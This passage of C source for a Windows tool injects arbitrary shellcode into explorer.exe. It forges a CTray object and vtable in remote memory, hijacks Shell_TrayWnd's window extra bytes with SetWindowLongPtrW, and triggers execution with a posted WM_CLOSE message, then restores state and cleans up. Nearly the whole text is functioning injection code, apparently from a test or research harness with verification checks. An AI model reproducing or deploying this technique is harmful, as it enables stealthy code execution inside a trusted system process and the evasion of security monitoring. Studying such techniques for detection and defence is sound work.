    printf("[+] GetWindowLongPtrW(index 0): CTray*=0x%llx\n",
           (unsigned long long)orig_ctray);

    if (!ReadProcessMemory(h_proc, (LPCVOID)orig_ctray, orig_obj,
                           sizeof(orig_obj), &rd)) {
        if (!ReadProcessMemory(h_proc, (LPCVOID)orig_ctray, orig_obj, 0x40, &rd)) {
            fprintf(stderr, "[-] ReadProcessMemory(CTray object) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        object_copy_size = 0x40;
    } else {
        object_copy_size = OBJECT_COPY_MAX;
    }
    orig_vtable = qword_at(orig_obj);
    if (orig_vtable == 0) {
        fprintf(stderr, "[-] CTray vtable pointer is NULL\n");
        goto cleanup;
    }
    if (!ReadProcessMemory(h_proc, (LPCVOID)orig_vtable, orig_entries,
                           sizeof(orig_entries), &rd) ||
        rd != sizeof(orig_entries)) {
        fprintf(stderr, "[-] ReadProcessMemory(CTray vtable) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    if (orig_entries[0] == 0 || orig_entries[1] == 0 || orig_entries[2] == 0) {
        fprintf(stderr, "[-] CTray vtable entries are incomplete (AddRef=0x%llx Release=0x%llx WndProc=0x%llx)\n",
                (unsigned long long)orig_entries[0],
                (unsigned long long)orig_entries[1],
                (unsigned long long)orig_entries[2]);
        goto cleanup;
    }
    printf("[+] CTray vtable=0x%llx AddRef=0x%llx Release=0x%llx WndProc=0x%llx\n",
           (unsigned long long)orig_vtable,
           (unsigned long long)orig_entries[0],
           (unsigned long long)orig_entries[1],
           (unsigned long long)orig_entries[2]);

    /* 4. Stage RX code page and RW data page. */
    remote_code = VirtualAllocEx(h_proc, NULL, CODE_PAGE_SIZE,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    remote_data = VirtualAllocEx(h_proc, NULL, DATA_PAGE_SIZE,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_code || !remote_data) {
        fprintf(stderr, "[-] VirtualAllocEx failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    code_addr = (uint64_t)(uintptr_t)remote_code;
    data_addr = (uint64_t)(uintptr_t)remote_data;
    printf("[+] VirtualAllocEx code=0x%llx (0x%lx bytes, RW -> RX)\n",
           (unsigned long long)code_addr, (unsigned long)CODE_PAGE_SIZE);
    printf("[+] VirtualAllocEx data=0x%llx (0x%lx bytes, RW)\n",
           (unsigned long long)data_addr, (unsigned long)DATA_PAGE_SIZE);

    memset(stub, 0xCC, sizeof(stub));
    stub_len = build_stub(stub, data_addr + STATE_OFFSET, code_addr + PAYLOAD_OFFSET,
                          (uint64_t)orig_ctray, orig_entries[2]);
    if (stub_len > PAYLOAD_OFFSET) {
        fprintf(stderr, "[-] internal error: wrapper stub too large (%lu bytes)\n",
                (unsigned long)stub_len);
        goto cleanup;
    }
    memset(code_buf, 0xCC, sizeof(code_buf));
    memcpy(code_buf, stub, stub_len);
    memcpy(code_buf + PAYLOAD_OFFSET, sc, sc_size);
    if (!WriteProcessMemory(h_proc, remote_code, code_buf,
                            PAYLOAD_OFFSET + sc_size, &wr) ||
        wr != PAYLOAD_OFFSET + sc_size) {
        fprintf(stderr, "[-] WriteProcessMemory(code) failed (error %lu, wrote %lu/%lu)\n",
                GetLastError(), (unsigned long)wr,
                (unsigned long)(PAYLOAD_OFFSET + sc_size));
        goto cleanup;
    }
    if (!VirtualProtectEx(h_proc, remote_code, CODE_PAGE_SIZE,
                          PAGE_EXECUTE_READ, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(RW -> RX) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    printf("[+] WriteProcessMemory: stub=%lu bytes payload=%lu bytes at 0x%llx (RX)\n",
           (unsigned long)stub_len, (unsigned long)sc_size,
           (unsigned long long)code_addr);

    memset(data_buf, 0, sizeof(data_buf));
    memcpy(data_buf, orig_obj, object_copy_size);
    {
        uint64_t new_vtable = data_addr + VTABLE_OFFSET;
        uint64_t new_entries[3];
        new_entries[0] = orig_entries[0];
        new_entries[1] = orig_entries[1];
        new_entries[2] = code_addr;                 /* wrapper stub WndProc */
        memcpy(data_buf, &new_vtable, sizeof(new_vtable));
        memcpy(data_buf + VTABLE_OFFSET, new_entries, sizeof(new_entries));
        /* STATE_OFFSET is zero (STATE_IDLE) from memset. */
    }
    if (!WriteProcessMemory(h_proc, remote_data, data_buf, sizeof(data_buf), &wr) ||
        wr != sizeof(data_buf)) {
        fprintf(stderr, "[-] WriteProcessMemory(data) failed (error %lu, wrote %lu/%lu)\n",
                GetLastError(), (unsigned long)wr,
                (unsigned long)sizeof(data_buf));
        goto cleanup;
    }
    printf("[+] WriteProcessMemory: new CTray object=0x%llx vtable=0x%llx WndProc=stub 0x%llx state=0x%llx\n",
           (unsigned long long)data_addr,
           (unsigned long long)(data_addr + VTABLE_OFFSET),
           (unsigned long long)code_addr,
           (unsigned long long)(data_addr + STATE_OFFSET));

    /* 5. Swap extra bytes index 0 to the new CTray object. */
    SetLastError(0);
    set_prev = SetWindowLongPtrW(hwnd, 0, (LONG_PTR)data_addr);
    if (set_prev != orig_ctray || GetLastError() != 0) {
        fprintf(stderr, "[-] SetWindowLongPtrW(index 0) failed (previous=0x%llx, expected=0x%llx, error %lu)\n",
                (unsigned long long)set_prev,
                (unsigned long long)orig_ctray,
                GetLastError());
        if (set_prev != orig_ctray) {
            SetWindowLongPtrW(hwnd, 0, orig_ctray);
            Sleep(SETTLE_MS);
        }
        goto cleanup;
    }
    swapped = TRUE;
    printf("[+] SetWindowLongPtrW(index 0): 0x%llx -> 0x%llx\n",
           (unsigned long long)orig_ctray, (unsigned long long)data_addr);

    /* 6. Trigger via WM_CLOSE. */
    if (!PostMessageW(hwnd, TRIGGER_MESSAGE, 0, 0)) {
        fprintf(stderr, "[-] PostMessage(%s) failed (error %lu)\n",
                TRIGGER_MESSAGE_NAME, GetLastError());
        goto cleanup;
    }
    printf("[+] PostMessage(%s): queued\n", TRIGGER_MESSAGE_NAME);

    /* 7. Wait for the wrapper stub to run the payload and write STATE_DONE. */
    start_ms = GetTickCount();
    for (;;) {
        if (!ReadProcessMemory(h_proc, (LPCVOID)(data_addr + STATE_OFFSET),
                               &state, sizeof(state), &rd) ||
            rd != sizeof(state)) {
            fprintf(stderr, "[-] ReadProcessMemory(state) failed (error %lu)\n",
                    GetLastError());
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = TRUE;
            }
            goto cleanup;
        }
        elapsed_ms = GetTickCount() - start_ms;
        if (state == STATE_DONE || elapsed_ms >= timeout_ms) {
            break;
        }
        Sleep(POLL_MS);
    }
    if (state != STATE_DONE) {
        fprintf(stderr, "[-] payload trigger timed out after %lu ms (state=%lu)\n",
                (unsigned long)timeout_ms, (unsigned long)state);
        if (state == STATE_RUNNING) {
            leave_remote = TRUE;
            fprintf(stderr, "[-] payload still running; leaving staged buffers allocated at code=0x%llx data=0x%llx\n",
                    (unsigned long long)code_addr, (unsigned long long)data_addr);
        }
        goto cleanup;
    }
    printf("[+] payload completion marker observed (state=DONE) after %lu ms\n",
           (unsigned long)elapsed_ms);

    /* 8. Restore original CTray pointer as soon as the payload returns. */
    SetLastError(0);
    restore_prev = SetWindowLongPtrW(hwnd, 0, orig_ctray);
    if (restore_prev != (LONG_PTR)data_addr || GetLastError() != 0) {
        fprintf(stderr, "[-] restoring extra bytes index 0 failed (previous=0x%llx, expected=0x%llx, error %lu)\n",
                (unsigned long long)restore_prev,
                (unsigned long long)data_addr,
                GetLastError());
        if (restore_prev == orig_ctray) {
            swapped = FALSE;
        } else {
            leave_remote = TRUE;
        }
        goto cleanup;
    }
    swapped = FALSE;
    printf("[+] SetWindowLongPtrW(index 0) restored: 0x%llx\n",
           (unsigned long long)orig_ctray);

    /* The stub sets the marker just before returning to the Shell_TrayWnd
     * wrapper, which still calls Release on the new vtable. Settle before
     * freeing the remote object/stub so that dispatch is complete. */
    Sleep(SETTLE_MS);

    /* 9. Verify explorer stability and payload side effects. */
    if (!IsWindow(hwnd) || GetWindowLongPtrW(hwnd, 0) != orig_ctray) {
        fprintf(stderr, "[-] Shell_TrayWnd state invalid after restore (IsWindow=%d index0=0x%llx)\n",
                IsWindow(hwnd),
                (unsigned long long)GetWindowLongPtrW(hwnd, 0));
        goto cleanup;
    }
    if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
        process_exited = TRUE;
        fprintf(stderr, "[-] target explorer process exited during injection\n");
        goto cleanup;
    }
    printf("[+] Shell_TrayWnd still valid and explorer pid=%lu still running\n",
           (unsigned long)target_pid);

    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR path[MAX_PATH + 64];
        DWORD n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        swprintf(path, sizeof(path) / sizeof(path[0]), L"%ls%lu.txt",
                 temp_dir, (unsigned long)target_pid);
        if (GetFileAttributesW(path) == INVALID_FILE_ATTRIBUTES) {
            fprintf(stderr, "[-] expected temp file not found: %ls\n", path);
            goto cleanup;
        }
        printf("[+] verified temp file created: %ls\n", path);
    } else if (result_check && strcmp(result_check, "print_message") == 0) {
        printf("[+] verified payload execution via completion marker (explorer has no inherited stdout for print_message)\n");
    } else {
        printf("[+] verified raw shellcode execution via completion marker\n");
    }

    rc = 0;

cleanup:
    if (swapped && h_proc) {
        SetLastError(0);
        restore_prev = SetWindowLongPtrW(hwnd, 0, orig_ctray);
        if (restore_prev == (LONG_PTR)data_addr && GetLastError() == 0) {
            swapped = FALSE;
            printf("[+] cleanup: restored extra bytes index 0 to 0x%llx\n",
                   (unsigned long long)orig_ctray);
            Sleep(SETTLE_MS);
        } else {
            leave_remote = TRUE;
            fprintf(stderr, "[-] cleanup: could not restore extra bytes index 0; leaving remote buffers allocated (code=0x%llx data=0x%llx)\n",
                    (unsigned long long)code_addr, (unsigned long long)data_addr);
        }
    }
    if (h_proc && !leave_remote && !process_exited) {
        if (remote_code) {
            VirtualFreeEx(h_proc, remote_code, 0, MEM_RELEASE);
        }
        if (remote_data) {
            VirtualFreeEx(h_proc, remote_data, 0, MEM_RELEASE);
        }
    } else if (leave_remote && h_proc) {
        fprintf(stderr, "[-] remote buffers intentionally left allocated: code=0x%llx data=0x%llx\n",
                (unsigned long long)code_addr, (unsigned long long)data_addr);
    }
    if (h_proc) {
        CloseHandle(h_proc);
    }
    if (sc_owned) {
        free((void *)sc);
    }
    (void)keep_victim;
    return rc;
}
